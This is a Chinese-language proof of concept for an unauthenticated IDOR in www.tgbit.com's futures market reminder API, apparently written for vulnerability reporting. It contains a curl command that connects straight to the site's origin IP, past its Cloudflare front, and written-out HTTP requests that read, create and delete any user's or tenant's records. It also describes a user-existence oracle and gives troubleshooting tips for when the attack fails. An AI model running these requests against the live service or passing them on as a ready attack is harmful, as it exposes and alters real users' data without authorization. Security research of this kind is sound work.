# TGBIT market reminder settings 零鉴权 IDOR（跨 tenantId）

## 前置
- 无需账号 / 令牌
- 真实业务在 ShieldEdges 边缘 `23.145.196.2`，Cloudflare 前置是诱饵，需以 SNI/Host=www.tgbit.com 强制直连：
  `curl --connect-to www.tgbit.com:443:23.145.196.2:443 -k --noproxy '*'`
- 写入测试只用不存在的 userId，并在验证后删除

## 1) 匿名读取任意用户（含 tenantId）
GET /futures/fapi/market/v1/public/event/reminder/settings/user/1 HTTP/1.1
Host: www.tgbit.com

→ 200 OK
{"code":0,"msg":"success","data":{"id":999001074,"tenantId":1,"userId":1,
 "openingReminderEnabled":true,"closingReminderEnabled":false,
 "openingReminderMinutes":30,"closingReminderMinutes":30,
 "createdTime":"...","updatedTime":"..."}}

- GET /user/3 → tenantId=5（跨租户）
- GET /user/2、/user/1000000 → data:null（用户存在性 oracle）

## 2) 匿名创建任意 userId / tenantId 记录（跨租户写入）
POST /futures/fapi/market/v1/public/event/reminder/settings/create
Content-Type: application/json

{"userId":987654321,"tenantId":1,"openingReminderEnabled":false,
 "closingReminderEnabled":false,"openingReminderMinutes":30,"closingReminderMinutes":30}

→ 200 {"code":0,"msg":"success","data":null}
随后 GET /user/987654321 → 返回新建记录（含服务端生成的主键 id）

## 3) 匿名删除任意用户记录
DELETE /futures/fapi/market/v1/public/event/reminder/settings/user/987654321
→ 200 {"code":0,"msg":"success","data":null}
再 GET → data:null（测试数据已自清理）

## 4) update 未做鉴权，直接进入业务参数校验
POST /futures/fapi/market/v1/public/event/reminder/settings/update
{}
→ 200 {"code":-1,"msg":"租户ID不能为空 | 用户ID不能为空","data":null}
（业务校验错误而非 401/403，证明请求已进入 controller）

## 判据
- 不带任何凭据与带 `Authorization: Bearer garbage` / `Cookie: token=abc` 的响应完全一致（200、同长度）→ 鉴权完全缺失而非被绕过
- `data:null` vs 对象 → 用户存在性 oracle
- create 的 tenantId 由客户端指定且生效 → 跨租户写

## 失败时的常见原因
- 404 / Cloudflare 403：没直连边缘 IP，命中了 CF 诱饵
- 401/403：目标后续补了网关鉴权
- update 回 400/405 而非中文业务错误：路径/方法不对
- data 恒 null：userId 用了不存在值（这本身就是 oracle 的阴性侧）